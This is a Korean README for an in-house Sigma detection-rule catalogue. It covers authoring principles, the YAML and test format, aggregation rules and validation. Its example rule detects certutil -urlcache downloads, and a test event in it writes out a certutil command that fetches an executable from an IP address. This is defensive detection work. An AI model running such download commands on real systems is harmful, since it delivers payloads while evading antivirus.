# SelS 자체 Sigma 규칙 카탈로그

이 폴더의 YAML 이 **원본**입니다. `python tools/sigma_build.py` 가 이것을 표준 Sigma 규칙
(`rules/sigma/sels/<분야>/<key>.yml`) 으로 만들고, 모든 규칙을 자동 검증합니다.
생성된 파일은 직접 고치지 마세요.

## 원칙
1. **전부 직접 작성합니다.** SigmaHQ 등 다른 규칙 저장소의 파일을 열거나 베끼지 않습니다.
   근거는 공개된 사실(MITRE ATT&CK 기법 설명, Microsoft/리눅스 공식 문서, 공개 취약점 공지)이고,
   제목·설명·조건 구성은 우리 말과 우리 방식으로 씁니다.
2. **한 규칙 = 한 가지 의심 행위.** 같은 도구라도 악용 방식이 다르면 다른 규칙으로 나눕니다
   (예: certutil 다운로드 / certutil 디코딩 / certutil 인증서 저장소 덤프).
3. **오탐을 줄이는 조건을 반드시 고민합니다.** 이미지 이름만으로 탐지하는 규칙은
   정상적으로 거의 쓰이지 않는 도구에만 허용합니다. 그 밖에는 명령줄 인자·부모 프로세스·경로를 함께 봅니다.
4. **시험이 없는 규칙은 규칙이 아닙니다.** 각 규칙에 탐지돼야 하는 이벤트(match) 1개 이상,
   **비슷하지만 정상인** 이벤트(nomatch) 1개 이상을 넣습니다. nomatch 는 "전혀 다른 이벤트"가 아니라
   같은 도구를 정상적으로 쓰는 경우여야 의미가 있습니다.
5. 제목과 설명은 **보안 담당자가 없는 중소기업 직원도 이해할 수 있는 한국어**로 씁니다.
   설명에는 "무엇을 하는 행위인지 + 왜 위험한지"를 1~2문장으로.

## 형식
```yaml
area: windows-lolbin            # 생성 폴더 이름 (보통 이 폴더 이름과 같게)
defaults:                       # 아래 규칙들에 공통으로 적용 (규칙에서 덮어쓸 수 있음, tags 는 합쳐짐)
  logsource: {product: windows, category: process_creation}
  tags: [attack.defense_evasion]
rules:
  - key: certutil-urlcache-download   # 전체 카탈로그에서 유일. 소문자/숫자/하이픈. 이것으로 고정 UUID 가 만들어짐
    title: certutil 로 인터넷에서 파일 내려받기
    description: 인증서 도구 certutil 의 -urlcache 옵션으로 원격 파일을 받는 행위. 공격자가 백신을 피해 악성 파일을 받을 때 쓴다.
    level: high                       # informational | low | medium | high | critical
    tags: [attack.command_and_control, attack.t1105]   # ATT&CK 기법(attack.tXXXX) 최소 1개 필수
    falsepositives: [일부 관리 스크립트]
    detection:                        # 표준 Sigma detection (수정자 contains/startswith/endswith/all/re/base64offset/cidr 등)
      sel_img:
        - Image|endswith: '\certutil.exe'
        - OriginalFileName: CertUtil.exe
      sel_cmd:
        CommandLine|contains|all: ['urlcache', 'http']
      condition: all of sel_*
    tests:
      match:
        - win: {EventID: 1, Channel: sysmon, Data: {Image: 'C:\Windows\System32\certutil.exe', CommandLine: 'certutil -urlcache -f http://198.51.100.5/a.exe a.exe'}}
      nomatch:
        - win: {EventID: 1, Channel: sysmon, Data: {Image: 'C:\Windows\System32\certutil.exe', CommandLine: 'certutil -store my'}}
```

### 시험 이벤트 종류 (실제 SelS 파서를 거쳐 만들어짐)
| 키 | 값 |
|---|---|
| `win` | `{EventID, Channel, Provider?, Data: {...}}` Channel 약칭: sysmon, security, system, application, powershell, powershell-classic, defender, taskscheduler, wmi, bits, dns-client |
| `syslog` | 리눅스 syslog/auth.log 한 줄 그대로 (`Dec  2 10:00:00 web01 sshd[123]: ...`) |
| `audit` | auditd 로그 한 줄 (auditd 파서 지원 후) |
| `web` | Apache/Nginx combined 형식 한 줄 |
| `fw` | UFW/iptables 커널 로그 또는 Windows pfirewall.log 한 줄 |
| `suricata` | eve.json 레코드 (dict) |

필드 이름은 `sels/sigma.py` 의 `_view_*` 함수가 정합니다 (Windows 는 이벤트 Data 필드 그대로,
4688 의 NewProcessName/ParentProcessName 은 Image/ParentImage 로도 매핑).
시험 IP 는 문서용 대역(192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)과 사설 대역만, 도메인은 example.com/.test 만 씁니다.

### 집계(횟수) 규칙과 묶음 시험
"짧은 시간에 여러 번" 같은 규칙은 집계 조건으로 씁니다. **timeframe 은 필수**입니다 (`30s`, `5m`, `1h`, `1d`, 최대 7일).
```yaml
    detection:
      sel: {sc-status: 404}
      filter: {cs-uri-stem|endswith: ['/favicon.ico', '/robots.txt']}
      timeframe: 5m
      condition: sel and not filter | count(cs-uri-stem) by c-ip > 30
```
| 형식 | 뜻 |
|---|---|
| `<조건> \| count() > N` | timeframe 안에 일치 이벤트가 N번 초과 |
| `<조건> \| count() by 필드 > N` | 필드 값(예: c-ip, src_ip, TargetUserName)마다 따로 센다. `by a, b` 처럼 여러 필드도 됨 |
| `<조건> \| count(필드) by 필드2 > N` | 필드2 값마다 **서로 다른 필드 값의 개수**가 N 초과 (예: 한 IP 가 시도한 서로 다른 계정 수) |
| `>=` | `>` 대신 쓸 수 있음. `<`, `=`, min/max/avg/sum, near 는 지원하지 않음 (미지원으로 실패) |

같은 그룹은 timeframe 하나에 한 번만 경보합니다. condition 은 목록이 아닌 문자열 하나여야 합니다.

집계 규칙의 시험:
```yaml
    tests:
      match_sequence:      # 필수. 각 묶음을 차례로 넣었을 때 끝날 때까지 한 번은 탐지돼야 함
        - - web: '203.0.113.5 - - [02/Dec/2026:10:00:00 +0900] "GET /a HTTP/1.1" 404 1 "-" "UA"'
          - web: '203.0.113.5 - - [02/Dec/2026:10:00:01 +0900] "GET /b HTTP/1.1" 404 1 "-" "UA"'
          # ... 기준(N)보다 하나 많게
      nomatch_sequence:    # 선택. 차례로 넣어도 탐지되면 안 되는 묶음 (예: 기준 이하, 같은 경로만 반복)
        - - web: '...'
      nomatch:             # 선택. 집계 전 조건(selection)에 일치하면 안 되는 단일 이벤트
        - web: '...'
      match:               # 선택. 집계 전 조건에 일치해야 하는 단일 이벤트
        - web: '...'
```
- 집계 규칙은 `match_sequence` 1개 이상 + (`nomatch` 또는 `nomatch_sequence`) 1개 이상이 필요합니다.
- 묶음은 1ms 간격으로 들어가며, 묶음마다 집계 상태를 비우고 시작합니다.
- `match_sequence`/`nomatch_sequence` 는 일반(단일 이벤트) 규칙에도 쓸 수 있습니다.
- 정상 로그 모음 시험에서는 각 파일의 이벤트가 **업무 시간 9시간에 고르게 퍼져 있다고 보고** 집계합니다.
  하루 동안 정상적으로 여러 번 일어나는 일(로그인, 404, sudo 등)에 걸리지 않도록 기준과 시간 창을 잡으세요.

## 검증
```
python tools/sigma_build.py --check --area <분야>     # 내 분야만 검증 (파일 안 씀)
python tools/sigma_build.py --perf                    # 전체 빌드 + 성능 측정 (통합 담당만)
```
검증 항목: 형식, logsource 지원, 컴파일, match/nomatch, **정상 로그 모음(tests/data/benign) 전체에서 오탐 0건**.

## 분야 (목표 개수)
| 폴더 | 내용 | 목표 |
|---|---|---|
| windows-lolbin-exec | 정상 Windows 도구 악용: 실행·다운로드·프록시 실행 | 175 |
| windows-lolbin-ops | 정상 도구 악용: 정찰·자격증명·방어 회피·측면 이동 | 175 |
| windows-powershell | PowerShell 스크립트 블록(4104)·명령줄 | 180 |
| windows-events | Security/System/Defender/작업 스케줄러 등 이벤트 ID 기반 | 130 |
| windows-sysmon | 레지스트리·네트워크·DNS·파일·이미지 로드·파이프·원격 스레드 | 200 |
| linux | syslog/auth/sudo/auditd | 220 |
| web-attack | 일반 웹 공격 기법 | 140 |
| web-product | 실제 악용된 제품·CMS 취약점 경로 | 140 |
| network-korea | 방화벽·Suricata 60 + 한국 환경 특화 80 | 140 |
| **합계** | | **1,500** |
